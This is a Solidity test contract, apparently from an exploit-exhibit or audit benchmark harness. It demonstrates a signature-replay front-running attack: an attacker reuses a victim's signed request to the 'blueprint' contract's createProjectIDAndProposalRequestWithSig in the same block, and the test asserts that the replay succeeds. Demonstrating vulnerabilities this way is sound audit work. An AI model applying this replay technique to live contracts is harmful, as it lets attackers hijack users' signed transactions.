// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_562_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        address eve = address(0xE7E);

        _victim(alice);
        _attacker(eve);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("replay-project");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Alice's legitimate call creates the project
        vm.prank(alice);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        // Eve replays the same signature in the same block
        vm.prank(eve);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndProposalRequestWithSig.selector,
                pid, rec, url, sig
            )
        );
        assertTrue(ok, "replay did not succeed (no vulnerability)");
    }
}
